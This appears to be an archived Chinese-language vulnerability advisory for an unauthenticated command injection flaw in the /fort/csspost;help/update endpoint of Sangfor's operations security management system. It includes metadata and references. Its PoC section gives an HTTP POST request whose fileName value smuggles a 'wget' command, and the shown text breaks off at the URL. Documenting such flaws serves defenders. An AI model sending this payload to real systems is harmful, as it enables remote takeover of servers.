---
title: 深信服运维安全管理系统 /fort/csspost;help/update 命令执行漏洞
cve: ''
severity: 严重
type: 命令执行
vendor: 深信服
product: 深信服运维安全管理系统
published: '2026-03-27'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/yKJAL3tl0lj9J4XQ_29C2NhOkvfJ0EQ4Q3EPgZ_CbCow0STAUqBfUIMq7srYGd6a4WW5QQ5TZFhYNM7T_19htDDLMiDvwZ1cCOXLjPjfi5jv6maXFM7nW3wf-o71WoqiScX5OEU6H_CQ
references:
- https://mrxn.net/jswz/sangfor_osm-csspost-update-rce.html
- https://stemcellsclinical.com/vulnerability?page=2
- https://github.com/master-abc/cve/issues/13
- https://vuldb.com/?id.340348
- https://cve.imfht.com/detail/CVE-2025-12916?lang=en
- https://github.com/master-abc/cve/issues/14
---

# 深信服运维安全管理系统 /fort/csspost;help/update 命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/yKJAL3tl0lj9J4XQ_29C2NhOkvfJ0EQ4Q3EPgZ_CbCow0STAUqBfUIMq7srYGd6a4WW5QQ5TZFhYNM7T_19htDDLMiDvwZ1cCOXLjPjfi5jv6maXFM7nW3wf-o71WoqiScX5OEU6H_CQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：命令执行
- **影响产品**：深信服运维安全管理系统
- **收录日期**：2026-03-27
- **PoC 状态**：Public

## 描述

深信服运维安全管理系统（Sangfor Operation Security Management System）是深信服科技股份有限公司面向企业级用户推出的一体化运维安全管理平台，提供网络设备管理、服务器监控、安全审计、配置管理、故障诊断等核心功能，广泛应用于政府、金融、能源、教育等行业的IT基础设施运维场景。该产品 /fort/csspost;help/update 接口存在命令执行漏洞，攻击者可通过 fileName 参数注入任意系统命令，未经授权在服务器上执行恶意指令，获取服务器权限，进而控制整个系统。

## PoC

```http
POST /fort/csspost;help/update HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded
Content-Length: 68
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
Accept-Encoding: gzip
Connection: close

fileName=1.zip;wget http://
```

独立文件：[`pocs/2026/2026_深信服运维安全管理系统-fort-csspost-help-update-命令执行漏洞.http`](../../pocs/2026/2026_深信服运维安全管理系统-fort-csspost-help-update-命令执行漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://mrxn.net/jswz/sangfor_osm-csspost-update-rce.html
- https://stemcellsclinical.com/vulnerability?page=2
- https://github.com/master-abc/cve/issues/13
- https://vuldb.com/?id.340348
- https://cve.imfht.com/detail/CVE-2025-12916?lang=en
- https://github.com/master-abc/cve/issues/14
